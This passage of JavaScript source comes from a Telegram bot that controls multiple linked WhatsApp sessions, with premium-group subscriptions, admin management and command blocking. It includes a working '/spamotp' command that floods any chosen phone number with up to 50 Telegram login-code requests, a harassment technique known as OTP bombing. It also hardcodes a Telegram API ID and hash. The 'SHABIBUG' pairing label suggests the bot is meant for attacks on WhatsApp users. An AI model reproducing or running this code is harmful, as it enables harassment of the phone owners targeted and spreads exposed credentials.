    }

    const args = ctx.message.text.split(" ")[1];
    if (!args) {
        return replyRich(ctx, `🪧 Format: /setcd 1s or /setcd 1m
        
📌 Example:
• /setcd 1s  → cooldown 1 seconds
• /setcd 30s → cooldown 30 seconds
• /setcd 1m  → cooldown 1 minutes
• /setcd 5m  → cooldown 5 minutes`);
    }

    const durationMatch = args.match(/^(\d+)([sm])$/);
    if (!durationMatch) {
        return replyRich(ctx, "❌ Incorrect format! Use: number + s (seconds) or m (minutes)\nContoh: 10s, 1m, 5m");
    }

    const value = parseInt(durationMatch[1]);
    const unit = durationMatch[2];
    let durationMs = 0;

    if (unit === 's') {
        durationMs = value * 1000;
    } else if (unit === 'm') {
        durationMs = value * 60 * 1000;
    }

    if (durationMs <= 0) {
        return replyRich(ctx, "❌ Duration must be greater than 0");
    }

    globalCooldownDuration = durationMs;

    const displayTime = unit === 's' ? `${value} seconds` : `${value} minutes`;
    return replyRichHTML(ctx, buildSuccessAlert(
        h.table(["Info", "Detail"], [
            [h.b("Cooldown"), h.esc(displayTime)],
            [h.b("Status"), "Successfully Updated"]
        ]),
        "Cooldown Configured"
    ), { parse_mode: "HTML" });
});


bot.use(async (ctx, next) => {
    try {
        if (!botActive) {
            if (ctx.from?.id === ownerID) {
                return replyRich(ctx, "SHABI BYPASS ENGIN");
            }
            return replyRich(ctx, "Tutor Dong doesn't like coming to PV here @Brand_Shabi_00");
        }
        await next();
    } catch (err) {}
});

let isWhatsAppConnected = false;
let linkedWhatsAppNumber = '';
let lastPairingMessage = null;
const usePairingCode = true;

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const premiumFile = './database/premium.json';
const cooldownFile = './database/cooldown.json';

const loadPremiumUsers = () => {
    try {
        const data = fs.readFileSync(premiumFile);
        return JSON.parse(data);
    } catch (err) {
        return {};
    }
};

const groupFile = path.join(__dirname, "allowedGroups.json");

function loadAllowedGroups() {
    try {
        if (!fs.existsSync(groupFile)) {
            fs.writeFileSync(groupFile, JSON.stringify({}, null, 2));
            return {};
        }
        const data = JSON.parse(fs.readFileSync(groupFile, "utf8"));
        return typeof data === "object" && !Array.isArray(data) ? data : {};
    } catch {
        return {};
    }
}

function saveAllowedGroups(data) {
    fs.writeFileSync(groupFile, JSON.stringify(data, null, 2));
}

function addPremiumGroup(groupId, duration, addedBy) {
    const groups = loadAllowedGroups();
    const expiryDate = moment()
        .add(duration, 'days')
        .tz('Asia/Jakarta')
        .format('DD-MM-YYYY');

    groups[groupId] = {
        expired: expiryDate,
        addedBy: addedBy
    };

    saveAllowedGroups(groups);
    return expiryDate;
}

function isPremiumGroup(groupId) {
    const groups = loadAllowedGroups();

    if (groups[groupId]) {
        const expiryDate = moment(groups[groupId].expired, 'DD-MM-YYYY');

        if (moment().isBefore(expiryDate)) {
            return true;
        } else {
            delete groups[groupId];
            saveAllowedGroups(groups);
            return false;
        }
    }
    return false;
}

function canAccessPremiumCommand(ctx, ownerId) {
    const userId = String(ctx.from.id);
    const chatId = String(ctx.chat.id);

    if (userId === ownerId) return true;
    if (ctx.chat.type === "private") return false;
    if (!isPremiumGroup(chatId)) return false;
    return true;
}

function removePremiumGroup(groupId) {
    const groups = loadAllowedGroups();
    delete groups[groupId];
    saveAllowedGroups(groups);
}

const savePremiumUsers = (users) => {
    fs.writeFileSync(premiumFile, JSON.stringify(users, null, 2));
};

const addPremiumUser = (userId, duration) => {
    const premiumUsers = loadPremiumUsers();
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');
    premiumUsers[userId] = expiryDate;
    savePremiumUsers(premiumUsers);
    return expiryDate;
};

const removePremiumUser = (userId) => {
    const premiumUsers = loadPremiumUsers();
    delete premiumUsers[userId];
    savePremiumUsers(premiumUsers);
};

const isPremiumUser = (userId) => {
    const premiumUsers = loadPremiumUsers();
    if (premiumUsers[userId]) {
        const expiryDate = moment(premiumUsers[userId], 'DD-MM-YYYY');
        if (moment().isBefore(expiryDate)) {
            return true;
        } else {
            removePremiumUser(userId);
            return false;
        }
    }
    return false;
};

const loadCooldown = () => {
    try {
        const data = fs.readFileSync(cooldownFile);
        return JSON.parse(data).cooldown || 5;
    } catch {
        return 5;
    }
};

const saveCooldown = (seconds) => {
    fs.writeFileSync(cooldownFile, JSON.stringify({ cooldown: seconds }, null, 2));
};

let cooldown = loadCooldown();
const userCooldowns = new Map();

function formatRuntime() {
    let sec = Math.floor(process.uptime());
    let hrs = Math.floor(sec / 3600);
    sec %= 3600;
    let mins = Math.floor(sec / 60);
    sec %= 60;
    return `${hrs}h ${mins}m ${sec}s`;
}

function formatMemory() {
    const usedMB = process.memoryUsage().rss / 1024 / 1024;
    return `${usedMB.toFixed(0)} MB`;
}

const sessions = new Map();
let senderMode = "ALL";
let activeSender = null;
const sessionsBaseDir = './session';

if (!fs.existsSync(sessionsBaseDir)) fs.mkdirSync(sessionsBaseDir, { recursive: true });

const sock = new Proxy({}, {
    get(target, prop) {
        if (prop === 'relayMessage' || prop === 'sendMessage') {
            return async (...args) => {
                const targets = [];
                if (senderMode === "ALL") {
                    targets.push(...sessions.values());
                } else if (senderMode === "SINGLE" && activeSender && sessions.has(activeSender)) {
                    targets.push(sessions.get(activeSender));
                }

                if (targets.length === 0) throw new Error("No active session");

                const promises = targets.map(sessionSock => {
                    if (typeof sessionSock[prop] === 'function') {
                        return sessionSock[prop](...args).catch(e => console.error(`Error sending message:`, e.message));
                    }
                });
                return Promise.all(promises);
            };
        }

        const fallbackSock = (senderMode === "SINGLE" && activeSender && sessions.get(activeSender)) ||
            Array.from(sessions.values())[0];

        if (fallbackSock && prop in fallbackSock) {
            const val = fallbackSock[prop];
            return typeof val === 'function' ? val.bind(fallbackSock) : val;
        }
        return undefined;
    }
});

const checkWhatsAppConnection = (ctx, next) => {
    if (sessions.size === 0) {
        replyRich(ctx, "🪧 ☇ No sender is connected. Use /connect to add a session.");
        return;
    }
    const args = ctx.message.text.split(" ");
    let choice = args[2] ? args[2].toUpperCase() : null;

    if (choice) {
        if (choice === "ALL") {
            senderMode = "ALL";
            replyRichHTML(ctx, buildSuccessAlert(
                h.table(["Info", "Detail"], [
                    [h.b("Mode"), "ALL"],
                    [h.b("Session"), h.esc(sessions.size)],
                ]),
                "Sender Selected"
            ), { parse_mode: "HTML" }).catch(() => {});
        } else {
            let specificSender = choice.replace(/[^0-9]/g, "");
            if (sessions.has(specificSender)) {
                senderMode = "SINGLE";
                activeSender = specificSender;
                replyRichHTML(ctx, buildSuccessAlert(
                    h.table(["Info", "Detail"], [
                        [h.b("Active Session"), h.esc(activeSender)]
                    ]),
                    "Sender Selected"
                ), { parse_mode: "HTML" }).catch(() => {});
            } else {
                replyRichHTML(ctx, buildErrorAlert(
                    h.table(["Info", "Detail"], [
                        [h.b("Session"), h.esc(choice)],
                        [h.b("Action"), "Using the previous settings"],
                    ]),
                    "Session Not Found"
                ), { parse_mode: "HTML" }).catch(() => {});
            }
        }
    } else {
        if (senderMode === "SINGLE" && (!activeSender || !sessions.has(activeSender))) {
            const firstSender = Array.from(sessions.keys())[0];
            if (firstSender) {
                activeSender = firstSender;
                replyRichHTML(ctx, buildWarningAlert(
                    h.table(["Info", "Detail"], [
                        [h.b("Sender active"), h.esc(activeSender)]
                    ]),
                    "Sender Dialihkan"
                ), { parse_mode: "HTML" }).catch(() => {});
            }
        }
    }

    next();
};

const startSesi = async (sessionId, ctx = null) => {
    // Baileys v7 is ESM; load it dynamically because this project uses CommonJS.
    const {
        default: makeWASocket,
        useMultiFileAuthState,
        fetchLatestBaileysVersion,
        DisconnectReason
    } = await import("@whiskeysockets/baileys");
    const store = makeInMemoryStore({
        logger: require('pino')().child({ level: 'silent', stream: 'store' })
    });

    const sessionPath = path.join(sessionsBaseDir, sessionId);
    const { state, saveCreds } = await useMultiFileAuthState(sessionPath);
    const { version } = await fetchLatestBaileysVersion();

    const sockInstance = makeWASocket({
        version,
        keepAliveIntervalMs: 30000,
        printQRInTerminal: !usePairingCode,
        logger: pino({ level: "silent" }),
        auth: state,
        browser: ['Mac OS', 'Safari', '10.15.7'],
        getMessage: async (key) => ({ conversation: '' }),
    });

    sockInstance.ev.on('creds.update', saveCreds);
    store.bind(sockInstance.ev);

    sockInstance.ev.on("messages.upsert", async (m) => {
        try {
            if (!m || !m.messages || !m.messages[0]) return;
            const msg = m.messages[0];
            const chatId = msg.key.remoteJid || "Not Known";
        } catch (error) {}
    });

    sockInstance.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'open') {
            sessions.set(sessionId, sockInstance);
            isWhatsAppConnected = true;

            if (ctx && lastPairingMessage && lastPairingMessage.phoneNumber === sessionId) {
                const connectedMenu = buildCommandStatusPanel("Status Proses", [
                    ["Number", `${lastPairingMessage.phoneNumber}`],
                    ["Pairing Code", `${lastPairingMessage.pairingCode}!`]
                ]);

                try {
                    await editRichCaption(ctx, lastPairingMessage.messageId, connectedMenu, { parse_mode: "HTML" });
                } catch (e) {}
            }

            console.log(chalk.bold.blue(`✅ Connect Successfull: ${sessionId}`));
        }

        if (connection === 'close') {
            sessions.delete(sessionId);
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(
                chalk.red(`WhatsApp connection ${sessionId} disconnected:`),
                shouldReconnect ?  'Attempting to reconnect' : 'Session has been logged out'
            );
            if (shouldReconnect) {
                setTimeout(() => startSesi(sessionId), 5000);
            } else {
                if (fs.existsSync(sessionPath)) {
                    fs.rmSync(sessionPath, { recursive: true, force: true });
                }
            }
            if (sessions.size === 0) isWhatsAppConnected = false;
        }
    });

    return sockInstance;
};

const initExistingSessions = () => {
    const folders = fs.readdirSync(sessionsBaseDir).filter(f => fs.statSync(path.join(sessionsBaseDir, f)).isDirectory());
    for (const folder of folders) {
        startSesi(folder);
    }
};

initExistingSessions();

bot.command("connect", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }

    const args = ctx.message.text.split(" ")[1];
    if (!args) return replyRich(ctx, "🪧 Format: /connect 92×××");

    const phoneNumber = args.replace(/[^0-9]/g, "");
    if (!phoneNumber) return replyRich(ctx, "❌ ☇ Invalid number");

    if (sessions.has(phoneNumber)) {
        return replyRichHTML(ctx, buildSuccessAlert(
            h.table(["Info", "Detail"], [
                [h.b("Number"), h.esc(phoneNumber)],
                [h.b("Status"), "Already connected"],
            ]),
            "Session Already Connected"
        ), { parse_mode: "HTML" });
    }

    try {
        const sockInstance = await startSesi(phoneNumber, ctx);

        setTimeout(async () => {
            const code = await sockInstance.requestPairingCode(phoneNumber, "SHABIBUG");
            const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;

            const pairingMenu = buildCommandStatusPanel("Status Proses", [
                ["Number", `${phoneNumber}`],
                ["Pairing Code", `${formattedCode}`]
            ]);

            const sentMsg = await replyRichPhoto(ctx, thumbnailUrls[0], {
                caption: pairingMenu,
                parse_mode: "HTML"
            });

            lastPairingMessage = {
                chatId: ctx.chat.id,
                messageId: sentMsg.message_id,
                phoneNumber,
                pairingCode: formattedCode
            };
        }, 3000);

    } catch (err) {
        console.error(err);
        replyRichHTML(ctx, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Error"), h.esc(err.message)]
            ]),
            "Failed to Prepare Pairing"
        ), { parse_mode: "HTML" });
    }
});

bot.command("listsender", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }
    if (sessions.size === 0) {
        return replyRich(ctx, "📭 ☇ No WhatsApp session yet. Use /connect to add one.");
    }
    const listRows = [];
    let i = 1;
    for (const [number] of sessions) {
        const activeMark = (senderMode === "SINGLE" && activeSender === number) ? " 🔥 ACTIVE" : "";
        listRows.push([
            String(i),
            `${h.code(h.esc(number))}${activeMark}`,
            "✅ Connected",
        ]);
        i++;
    }
    replyRichHTML(ctx, buildSenderListRichHTML(listRows, senderMode, activeSender), { parse_mode: "HTML" });
});

bot.command("setsender", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return replyRichHTML(ctx, buildUsagePanel(
            "Format Set Sender", [
                ["Format", "/setsender <mode>"],
                ["Mode all", "Using all sender"],
                ["Mode single", "Use one sender"],
            ],
            "/setsender all"
        ), { parse_mode: "HTML" });
    }
    const mode = args[1].toLowerCase();
    if (mode === "all") {
        senderMode = "ALL";
        activeSender = null;
        replyRichHTML(ctx, buildSuccessAlert(
            h.table(["Info", "Detail"], [
                [h.b("Mode sender default"), "ALL"],
                [h.b("Action"), "Will use all connected senders"],
            ]),
            "Sender Mode Changed"
        ), { parse_mode: "HTML" });
    } else if (mode === "single") {
        if (sessions.size === 0) {
            return replyRichHTML(ctx, buildErrorAlert(
                h.details("Guide", h.blockquote(`Use ${h.code("/connect")} first.`, "Connect Sender"), true),
                "No Session Yet"
            ), { parse_mode: "HTML" });
        }
        senderMode = "SINGLE";
        if (!activeSender || !sessions.has(activeSender)) {
            activeSender = Array.from(sessions.keys())[0];
        }
        replyRichHTML(ctx, buildSuccessAlert(
            [
                h.table(["Info", "Detail"], [
                    [h.b("Mode sender default"), "SINGLE"],
                    [h.b("Sender active"), h.esc(activeSender)],
                    [h.b("Total sender"), h.esc(sessions.size)],
                ]),
                h.details("Guide", h.blockquote(`Use ${h.code("/selectsender")} to select another sender.`, "Select Sender"), true),
            ].join(""),
            "Sender Mode Changed"
        ), { parse_mode: "HTML" });
    } else {
        replyRichHTML(ctx, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Mode"), h.esc(mode)],
                [h.b("Selection"), "all or single"],
            ]),
            "Unknown Mode"
        ), { parse_mode: "HTML" });
    }
});

bot.command("selectsender", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }
    if (senderMode !== "SINGLE") {
        return replyRichHTML(ctx, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Current mode"), h.esc(senderMode)],
                [h.b("Guide"), "/setsender single"],
            ]),
            "Incorrect Mode"
        ), { parse_mode: "HTML" });
    }
    if (sessions.size === 0) {
        return replyRichHTML(ctx, buildErrorAlert("No session is connected!", "No Session Yet"), { parse_mode: "HTML" });
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        const rows = Array.from(sessions.keys()).map((s, i) => [String(i + 1), h.code(h.esc(s))]);
        return replyRichHTML(ctx, [
            h.h1("📱 Sender List"),
            h.table(["No", "Sender"], rows),
            h.details("How to Use", h.blockquote(`${h.code("/selectsender <sender_number>")}<br/>Example: ${h.code("/selectsender 1")}`, "Select Sender"), true),
            h.footer(BRAND),
        ].join(""), { parse_mode: "HTML" });
    }
    const index = parseInt(args[1]) - 1;
    const senders = Array.from(sessions.keys());
    if (isNaN(index) || index < 0 || index >= senders.length) {
        return replyRichHTML(ctx, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Valid Selection"), `1-${h.esc(senders.length)}`],
            ]),
            "Invalid Selection"
        ), { parse_mode: "HTML" });
    }
    activeSender = senders[index];
    replyRichHTML(ctx, buildSuccessAlert(
        h.table(["Info", "Detail"], [
            [h.b("Sender active"), h.esc(activeSender)],
            [h.b("Mode"), "SINGLE"],
            [h.b("Total sender"), h.esc(sessions.size)],
        ]),
        "Active Sender Changed"
    ), { parse_mode: "HTML" });
});

bot.command("delsender", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        const rows = Array.from(sessions.keys()).map((s, i) => [String(i + 1), h.code(h.esc(s))]);
        return replyRichHTML(ctx, [
            h.h1("📱 Sender List"),
            h.table(["No", "Sender"], rows),
            h.details("How to Use", h.blockquote(`${h.code("/delsender <sender_number>")}<br/>Example: ${h.code("/delsender 1")}`, "Delete Sender"), true),
            h.footer(BRAND),
        ].join(""), { parse_mode: "HTML" });
    }
    const index = parseInt(args[1]) - 1;
    const senders = Array.from(sessions.keys());
    if (isNaN(index) || index < 0 || index >= senders.length) {
        return replyRichHTML(ctx, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Valid Selection"), `1-${h.esc(senders.length)}`],
            ]),
            "Invalid Selection"
        ), { parse_mode: "HTML" });
    }
    const numberToDelete = senders[index];

    try { sessions.get(numberToDelete).end(); } catch (e) {}
    sessions.delete(numberToDelete);

    const sessionPath = path.join(sessionsBaseDir, numberToDelete);
    if (fs.existsSync(sessionPath)) {
        fs.rmSync(sessionPath, { recursive: true, force: true });
    }

    replyRichHTML(ctx, buildSuccessAlert(
        h.table(["Info", "Detail"], [
            [h.b("Session"), h.esc(numberToDelete)],
            [h.b("Sisa session"), h.esc(sessions.size)],
        ]),
        "Session Successfully Deleted"
    ), { parse_mode: "HTML" });
});

const checkCooldown = (ctx, next) => {
    const userId = ctx.from.id;
    const now = Date.now();

    if (userCooldowns.has(userId)) {
        const lastUsed = userCooldowns.get(userId);
        const diff = (now - lastUsed) / 1000;

        if (diff < cooldown) {
            const remaining = Math.ceil(cooldown - diff);
            replyRichHTML(ctx, buildWarningAlert(
                h.table(["Info", "Detail"], [
                    [h.b("Please waiting"), `${h.esc(remaining)} seconds`]
                ]),
                "Cooldown Active"
            ), { parse_mode: "HTML" });
            return;
        }
    }

    userCooldowns.set(userId, now);
    next();
};

const checkPremium = (ctx, next) => {
    if (!isPremiumUser(ctx.from.id)) {
        replyRich(ctx, "❌ You Do Not Have Premium Access");
        return;
    }
    next();
};

bot.command("addgroup", async (ctx) => {
    if (ctx.from.id != ownerID && !isAdmin(ctx.from.id.toString())) {
        return replyRich(ctx, "❌ ☇ Owner or admin access only");
    }
    if (ctx.chat.type === "private") {
        return replyRich(ctx, "❌ Use this command inside a group.");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return replyRich(ctx, "🪧 ☇ Format: /addgroup 30");
    }

    const duration = parseInt(args[1]);
    if (isNaN(duration)) {
        return replyRich(ctx, "❌ Duration must be a number (days)");
    }

    const groupId = String(ctx.chat.id);
    const addedBy = String(ctx.from.id);

    const expiryDate = addPremiumGroup(groupId, duration, addedBy);

    replyRichHTML(ctx, buildSuccessAlert(
        h.table(["Info", "Detail"], [
            [h.b("Group"), h.esc(groupId)],
            [h.b("Duration"), `${h.esc(duration)} days`],
            [h.b("Expired"), h.esc(expiryDate)],
            [h.b("Added By"), h.esc(addedBy)],
        ]),
        "Premium Group Activated"
    ), { parse_mode: "HTML" });
});

bot.command("listgroup", async (ctx) => {
    if (ctx.from.id != ownerID && !isAdmin(ctx.from.id.toString())) {
        return replyRich(ctx, "❌ Owner/admin access only.");
    }

    const groups = loadAllowedGroups();
    const keys = Object.keys(groups);

    if (keys.length === 0) {
        return replyRich(ctx, "📭 There are no premium groups.");
    }

    replyRichHTML(ctx, [
        h.h1("📜 LIST GROUP PREMIUM"),
        h.table(["No", "Group", "Expired", "Added By"], keys.map((id, index) => [
            String(index + 1),
            h.code(h.esc(id)),
            h.esc(groups[id].expired),
            h.esc(groups[id].addedBy),
        ])),
        h.footer(BRAND),
    ].join(""), { parse_mode: "HTML" });
});

bot.command("delgroup", async (ctx) => {
    if (ctx.from.id != ownerID && !isAdmin(ctx.from.id.toString())) {
        return replyRich(ctx, "❌ Owner/admin access only.");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return replyRich(ctx, "🪧 ☇ Format: /delgroup -100xxxxxxxxxx");
    }

    const groupId = args[1];
    const groups = loadAllowedGroups();

    if (!groups[groupId]) {
        return replyRich(ctx, "❌ Group not found.");
    }

    delete groups[groupId];
    saveAllowedGroups(groups);

    replyRichHTML(ctx, buildSuccessAlert(
        h.table(["Info", "Detail"], [
            [h.b("Group"), h.esc(groupId)]
        ]),
        "Group Successfully Deleted"
    ), { parse_mode: "HTML" });
});

const API_ID = 31521765;
const API_HASH = "947c1bd54edc058625afe23c3554c858";

const otpQueue = new Map();

bot.command("spamotp", async (ctx) => {
    const args = ctx.message.text.split(" ").slice(1);
    if (args.length < 2) {
        return replyRichHTML(ctx, buildUsagePanel(
            "Format Spam OTP", [
                ["Format", "/spamotp 923279004242 quantity"],
                ["Quantity", "1-50"],
            ],
            "/spamotp 923279004242 5"
        ), { parse_mode: "HTML" });
    }

    const phoneNumber = args[0].replace(/[^0-9]/g, '');
    const jumlah = parseInt(args[1]);

    if (isNaN(jumlah) || jumlah < 1 || jumlah > 50) {
        return replyRich(ctx, "Quantity must be between 1 and 50");
    }

    await sendMultipleOTP(ctx, phoneNumber, jumlah);
});

async function sendMultipleOTP(ctx, phoneNumber, jumlah) {
    const statusMsg = await replyRichHTML(ctx, buildOtpStatusRichHTML("START DELIVERY OTP", [
        ["Target", `+${phoneNumber}`],
        ["Quantity", `${jumlah} OTP`],
        ["Status", "Preparing..."],
    ], [
        [true, "Target validation completed"],
        [false, "Waiting to send OTP"],
    ]), { parse_mode: "HTML" });

    const results = [];

    for (let i = 1; i <= jumlah; i++) {
        try {
            await editRichText(ctx, statusMsg.message_id, buildOtpStatusRichHTML("DELIVERY OTP", [
                ["Target", `+${phoneNumber}`],
                ["Quantity", `${jumlah} OTP`],
                ["Sent", `${i - 1}/${jumlah}`],
                ["Sending", `OTP ke-${i}...`],
            ], [
                [true, "Request running"],
                [false, "Waiting for Telegram response"],
            ]), { parse_mode: "HTML" });

            const result = await sendSingleOTP(phoneNumber);
            results.push({
                attempt: i,
                success: true,
                timestamp: new Date().toLocaleTimeString()
            });

            if (i < jumlah) {
                await sleep(5000);
            }

        } catch (error) {
            results.push({
                attempt: i,
                success: false,
                error: error.message
            });
        }
    }

    const successCount = results.filter(r => r.success).length;

    await editRichText(ctx, statusMsg.message_id, buildOtpResultRichHTML(phoneNumber, jumlah, successCount, results), { parse_mode: "HTML" });

    await replyRichHTML(ctx, buildOtpInfoRichHTML(phoneNumber), { parse_mode: "HTML" });
}

async function sendSingleOTP(phoneNumber) {
    const session = new StringSession('');
    const client = new TelegramClient(session, API_ID, API_HASH, {
        connectionRetries: 1,
        timeout: 10000
    });

    try {
        await client.connect();
        const result = await client.sendCode({
            apiId: API_ID,
            apiHash: API_HASH
        }, phoneNumber);

        await client.disconnect();
        return result;

    } catch (error) {
        throw error;
    }
}

function isCommandBlocked(cmd) {
    return cmdData.blocked.includes(cmd);
}

const adminFile = path.join(__dirname, "admin.json");

function loadAdmins() {
    if (!fs.existsSync(adminFile)) {
        fs.writeFileSync(adminFile, JSON.stringify([]));
    }
    return JSON.parse(fs.readFileSync(adminFile));
}

function saveAdmins(admins) {
    fs.writeFileSync(adminFile, JSON.stringify(admins, null, 2));
}

function addAdminUser(userId) {
    let admins = loadAdmins();
    if (admins.includes(userId)) return false;
    admins.push(userId);
    saveAdmins(admins);
    return true;
}

function delAdminUser(userId) {
    let admins = loadAdmins();
    if (!admins.includes(userId)) return false;
    admins = admins.filter(id => id !== userId);
    saveAdmins(admins);
    return true;
}

function isAdmin(userId) {
    let admins = loadAdmins();
    return admins.includes(userId);
}

bot.command("addadmin", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return replyRich(ctx, "🪧 ☇ Format: /addadmin 12345678");
    }

    const userId = args[1];
    const success = addAdminUser(userId);

    if (success) {
        replyRichHTML(ctx, buildSuccessAlert(
            h.table(["Info", "Detail"], [
                [h.b("User ID"), h.esc(userId)]
            ]),
            "Admin Successfully Added"
        ), { parse_mode: "HTML" });
    } else {
        replyRichHTML(ctx, buildWarningAlert(
            h.table(["Info", "Detail"], [
                [h.b("User ID"), h.esc(userId)]
            ]),
            "Already an Admin"
        ), { parse_mode: "HTML" });
    }
});

bot.command("deladmin", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return replyRich(ctx, "❌ ☇ Owner access only");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return replyRich(ctx, "🪧 ☇ Format: /deladmin 12345678");
    }

    const userId = args[1];
    const success = delAdminUser(userId);

    if (success) {
        replyRichHTML(ctx, buildSuccessAlert(
            h.table(["Info", "Detail"], [
                [h.b("User ID"), h.esc(userId)]
            ]),
            "Admin Successfully Removed"
        ), { parse_mode: "HTML" });
    } else {
        replyRichHTML(ctx, buildWarningAlert(
            h.table(["Info", "Detail"], [
                [h.b("User ID"), h.esc(userId)]
            ]),
            "Not an Admin"
        ), { parse_mode: "HTML" });
    }
});

const cmdFile = "./cmd.json";

let cmdData = { blocked: [] };

if (fs.existsSync(cmdFile)) {
    try {
        cmdData = JSON.parse(fs.readFileSync(cmdFile));
    } catch (err) {
        cmdData = { blocked: [] };
    }
}

function saveCmd() {
    fs.writeFileSync(cmdFile, JSON.stringify(cmdData, null, 2));
}

bot.command("blockcmd", async (ctx) => {
    if (ctx.from.id != ownerID && !isAdmin(ctx.from.id.toString())) {
        return replyRich(ctx, "❌ Owner/admin access only");
    }

    const args = ctx.message.text.split(" ");

    if (args.length < 2) {
        return replyRichHTML(ctx, buildUsagePanel("Format Block Command", [
            ["Format", "/blockcmd /command"]
        ], "/blockcmd /xcall"), { parse_mode: "HTML" });
    }

    const command = args[1].toLowerCase();

    if (!cmdData.blocked.includes(command)) {
        cmdData.blocked.push(command);
        saveCmd();
    }

    replyRichHTML(ctx, buildWarningAlert(
        h.table(["Info", "Detail"], [
            [h.b("Command"), h.code(h.esc(command))]
        ]),
        "Command Successfully Blocked"
    ), { parse_mode: "HTML" });
});

bot.command("bukacmd", async (ctx) => {
    if (ctx.from.id != ownerID && !isAdmin(ctx.from.id.toString())) {
        return replyRich(ctx, "❌ Owner/admin access only");
    }

    const args = ctx.message.text.split(" ");

    if (args.length < 2) {
        return replyRichHTML(ctx, buildUsagePanel("Unblock Command Format", [
            ["Format", "/bukacmd /command"]
        ], "/bukacmd /xcall"), { parse_mode: "HTML" });
    }

    const command = args[1].toLowerCase();

    cmdData.blocked = cmdData.blocked.filter(c => c !== command);

    saveCmd();

    replyRichHTML(ctx, buildSuccessAlert(
        h.table(["Info", "Detail"], [
            [h.b("Command"), h.code(h.esc(command))]
        ]),
        "Command Has Been Unblocked"
    ), { parse_mode: "HTML" });
});

bot.start(async (ctx) => {
    try {
        const totalram = os.totalmem();
        const inforampanel = `${(totalram / 1024 / 1024 / 1024).toFixed(2)} GB`;
        const date = new Date().toLocaleString("en-GB", {
            dateStyle: "full",
            timeStyle: "short"
        });
        const runtimeStatus = formatRuntime();
        const memoryStatus = formatMemory();
        const displayName = ctx.from.first_name || ctx.from.username || "User";

        if (!canAccessPremiumCommand(ctx, ownerID)) {
            if (ctx.chat.type === "private") {
                return replyRich(ctx, "❌ This command can only be used in premium groups.");
            }
            return replyRich(ctx, "❌ This group has no premium access or its premium has expired.\n\nUse /addgroup to activate premium.");
        }

        const buttonsHtml = richButtonGrid([
            [richButton('<tg-emoji emoji-id="4958830950604604428">✨</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫𝐬', "option_developers", "primary")],
            [richButton('<tg-emoji emoji-id="5053469210647201144">📋</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧', "option_information", "success")],
            [richButton('<tg-emoji emoji-id="4958642964181025908">✨</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐂𝐫𝐞𝐚𝐭𝐞', "option_create", "success")],
            [
                richButton('<tg-emoji emoji-id="4956390086330549100">✨</tg-emoji> 𝐒𝐮𝐩𝐩𝐨𝐫𝐭', "page4", "primary"),
                richButton('<tg-emoji emoji-id="4956247175588742152">✨</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐌𝐞𝐧𝐮', "page2", "success")
            ],
            [richButton('<tg-emoji emoji-id="4958728373900674046">✨</tg-emoji> ❤️ Love', "love_media", "danger")]
        ]);

        const richHtml = buildHomeRichHTML() + buttonsHtml;

        await sendRich(ctx.chat.id, richHtml, {});

    } catch (err) {
        console.error("⚠️ Error /start:", err.message);
        replyRich(ctx, "❌ An internal error occurred.");
    }
});

bot.action("start", async (ctx) => {
    try {
        const runtimeStatus = formatRuntime();
        const memoryStatus = formatMemory();
        const date = new Date().toLocaleString("en-GB", {
            dateStyle: "full",
            timeStyle: "short"
        });
        const displayName = ctx.from.first_name || ctx.from.username || "User";
        const totalram = os.totalmem();
        const inforampanel = `${(totalram / 1024 / 1024 / 1024).toFixed(2)} GB`;

        if (!canAccessPremiumCommand(ctx, ownerID)) {
            if (ctx.chat.type === "private") {
                await ctx.answerCbQuery();
                return replyRich(ctx, "❌ This command can only be used in premium groups.");
            }
            await ctx.answerCbQuery();
            return replyRich(ctx, "❌ This group has no premium access or its premium has expired.\n\nUse /addgroup to activate premium.");
        }

        await ctx.deleteMessage().catch(() => {});

        const buttonsHtml = richButtonGrid([
            [richButton('<tg-emoji emoji-id="4958830950604604428">✨</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫𝐬', "option_developers", "primary")],
            [richButton('<tg-emoji emoji-id="5053469210647201144">📋</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧', "option_information", "success")],
